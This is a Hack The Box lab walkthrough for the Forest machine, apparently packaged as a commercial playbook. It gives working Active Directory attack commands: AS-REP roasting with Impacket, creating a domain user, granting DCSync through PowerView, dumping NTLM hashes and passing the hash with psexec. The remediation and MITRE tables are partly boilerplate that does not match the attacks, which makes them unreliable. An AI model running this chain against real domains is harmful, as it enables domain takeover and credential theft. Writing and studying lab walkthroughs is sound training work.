# ⚡ SecLabs Playbook: Forest

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Windows-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Easy-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Forest** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Forest` |
| **Platform** | Hack The Box |
| **OS** | Windows |
| **Tier** | Easy |
| **CVE(s)** | N/A |
| **Initial Entry** | AS-REP Roasting (svc-alfresco, Kerberos Pre-Auth disabled) |
| **Escalation Path** | WriteDACL abuse (Exchange Windows Permissions) -> DCSync -> PtH |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | AS-REP Roasting (svc-alfresco, Kerberos Pre-Auth disabled) |
| **04** | **Privilege Escalation** | WriteDACL abuse (Exchange Windows Permissions) -> DCSync -> PtH |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

| Field | Detail |
| --- | --- |
| Name | Forest |
| OS | Windows Server 2016 (Domain Controller) |
| Difficulty | Easy |
| CVE | N/A |
| Initial Access | AS-REP Roasting (Kerberos Pre-Auth disabled) |
| Privilege Escalation | WriteDACL abuse via Exchange Windows Permissions -> DCSync |

---

## Reconnaissance

An Nmap scan identifies this machine as a Domain Controller for the `htb.local` domain, with common AD services exposed: DNS (53), Kerberos (88), LDAP (389), SMB (445), and WinRM (5985).

![step_01.png](./images/step_01.png)

## Enumeration

LDAP allows anonymous authentication, enabling enumeration of all domain users and groups. Among the discovered accounts, `svc-alfresco` (a service account for the Alfresco content management system) has Kerberos Pre-Authentication disabled, making it vulnerable to AS-REP Roasting.

![step_02.png](./images/step_02.png)

## Exploitation

Using Impacket's `GetNPUsers`, an AS-REP hash is requested for `svc-alfresco` without needing credentials:

```
impacket-GetNPUsers htb.local/ -dc-ip 10.10.10.161
impacket-GetNPUsers htb.local/svc-alfresco -dc-ip 10.10.10.161 -no-pass -request -format hashcat -outputfile asrep.hash
```

The AS-REP hash is cracked offline with Hashcat, revealing the password: `s3rvice`.

![step_03.png](./images/step_03.png)

![step_04.png](./images/step_04.png)

With valid credentials, WinRM (port 5985) provides an interactive shell using Evil-WinRM.

![step_05.png](./images/step_05.png)

### Phase 5: Proof of Compromise & Flag Capture

#### User Proof Flag Verification

![step_06.png](./images/step_06.png)

## Privilege Escalation

BloodHound analysis reveals that the `Exchange Windows Permissions` group has **WriteDACL** permissions over the `HTB.LOCAL` domain object. This is a well-known misconfiguration introduced by Microsoft Exchange during installation.

![step_07.png](./images/step_07.png)

The `svc-alfresco` account is a member of `Account Operators`, which grants the ability to add users to the `Exchange Windows Permissions` group. The attack chain is:

1. Create a new user and add it to `Exchange Windows Permissions`
2. Use WriteDACL to grant DCSync rights on the domain object
3. Perform DCSync to dump all NTLM hashes
4. Pass-the-Hash as Administrator

![step_08.png](./images/step_08.png)

The DCSync attack replicates directory changes (as a domain controller would), extracting the Administrator's NTLM hash. Using `impacket-psexec` with the hash grants a SYSTEM shell.

#### Root / System Proof Flag Verification

![step_09.png](./images/step_09.png)

![step_10.png](./images/step_10.png)

![step_11.png](./images/step_11.png)

![step_12.png](./images/step_12.png)

> 
> 
> 
> # Escalada por “Exchange Windows Permissions” → DCSync
> 

> **Assessment Query / Target Milestone:** > ## ¿Qué detecta BloodHound?
> 
> Uno de los paths muestra que el grupo **Exchange Windows Permissions** tiene el permiso **WriteDACL** sobre el **objeto de dominio** `HTB.LOCAL`.
> 
> - **WriteDACL** = puede **modificar la ACL** del objeto (añadir entradas).
> - Si añadimos una ACE que conceda **DCSync** (tres derechos extendidos de replicación) a un usuario nuestro, podremos **replicar secretos** del AD (NTDS) como si fuésemos un DC.
> 
> > DCSync implica:
> > 
> > 
> > `Replicating Directory Changes`, `Replicating Directory Changes All` y `Replicating Directory Changes In Filtered Set` sobre el **objeto de dominio**.
> > 
> 
> ---
> 
> ## Pasos prácticos (desde WinRM)
> 
> 1. **Crear usuario “john”** y meterlo en los grupos necesarios
>     
>     (EWP para poder cambiar la ACL del dominio; Remote Management Users para poder usar WinRM con él si hace falta):
>     
> 
> ```powershell
> net user john abc123! /add /domain
> net group "Exchange Windows Permissions" john /add
> net localgroup "Remote Management Users" john /add
> 
> ```
> 
> 1. **Cargar PowerView** (para manipular ACLs con comodidad):
> 
> ```powershell
> # Subir PowerView.ps1 y cargarlo
> # (ejemplo, ya cargado desde Evil-WinRM)
> . .\PowerView.ps1
> 
> ```
> 
> 1. **Conceder DCSync a “john”** en el objeto de dominio
>     
>     Usamos credenciales de **john** para que su token ya incluya EWP (evita esperar al refresco de token):
>     
> 
> ```powershell
> $pass = ConvertTo-SecureString 'abc123!' -AsPlainText -Force
> $cred = New-Object System.Management.Automation.PSCredential('HTB\john',$pass)
> 
> # Identificador del dominio (DN)
> $DomainDN = (Get-Domain).DistinguishedName   # ej: "DC=htb,DC=local"
> 
> # Añadir DCSync (PowerView agrega las 3 ACE necesarias)
> Add-ObjectACL -TargetIdentity $DomainDN -PrincipalIdentity 'john' -Rights DCSync -Credential $cred -Verbose
> 
> ```
> 
> > Verificación (opcional):
> > 
> 
> ```powershell
> Get-ObjectAcl -DistinguishedName $DomainDN -ResolveGUIDs | ? {$_.IdentityReference -match '^HTB\\john$' -and $_.ActiveDirectoryRights -match 'ExtendedRight'}
> 
> ```
> 
> 1. **DCSync con Impacket** (desde Kali) usando la cuenta “john”:
> 
> ```bash
> impacket-secretsdump 'htb.local/john:abc123!@10.10.10.161'
> # → obtendrás los NTLM (incluido Administrator)
> 
> ```
> 
> > Si ves un aviso tipo RemoteOperations failed: ... access_denied pero a continuación Using the DRSUAPI method… y te saca los hashes, el DCSync ha funcionado.
> > 
> 1. **Abusar del hash de Administrator** para RCE (psexec):
> 
> ```bash
> impacket-psexec administrator@10.10.10.161 -hashes 'aad3b435b51404eeaad3b435b51404ee:<NTLM_ADMIN>'
> 
> ```
> 
> Con la shell de admin, lee la flag:
> 
> ```bash
> type C:\Users\Administrator\Desktop\root.txt
> 
> ```
> 
> ---
> 
> ## Por qué funciona
> 
> - **EWP** (creado por Exchange) está **mal delegado** con **WriteDACL** sobre el dominio.
> - Cualquier miembro de EWP puede **añadir ACEs** al objeto de dominio → **otorgarse DCSync**.
> - Con DCSync podemos **replicar** secretos de AD (como lo haría un DC) y obtener **hashes** de todas las cuentas.
> 
> ---
> 
> ## Problemas comunes y cómo evitaros
> 
> - **El token no incluye EWP aún**: usa `Credential $cred` de **john** al llamar a `Add-ObjectACL` (así se autentica nuevo y hereda el grupo).
> - **Objetivo equivocado**: asegúrate de pasar `TargetIdentity (Get-Domain).DistinguishedName` (el **objeto de dominio**), no el DC (equipo).
> - **AV bloquea PowerView**: renómbralo o usa versión “minificada”; como alternativa, `Add-DomainObjectAcl` de PowerSploit o `dacledit.py` (impacket).
> - **DCSync denegado**: confirma que ves las 3 ACEs de replicación para `HTB\john` en el ACL del dominio.
> 
> ---
> 
> ## Limpieza (si procede en el lab)
> 
> ```powershell
> # Quitar ACEs DCSync
> Remove-ObjectACL -TargetIdentity $DomainDN -PrincipalIdentity 'john' -Rights DCSync
> # Sacar de grupos y borrar user
> net group "Exchange Windows Permissions" john /del
> net localgroup "Remote Management Users" john /del
> net user john /del /domain
> 
> ```
>

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **AS-REP Roasting (svc-alfresco, Kerberos Pre-Auth disabled)** | Apply zero-trust ingress filtering, patch exposed service to latest vendor release, and mandate MFA. | `powershell -Command "Test-NetConnection -ComputerName $TARGET_IP -Port $EXPOSED_PORT"` |
| **WriteDACL abuse (Exchange Windows Permissions) -> DCSync -> PtH** | Implement LAPS for local administrator password rotation and audit token privileges. | `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (AS-REP Roasting (svc-alfresco, Kerberos Pre-Auth disabled)) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (WriteDACL abuse (Exchange Windows Permissions) -> DCSync -> PtH) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
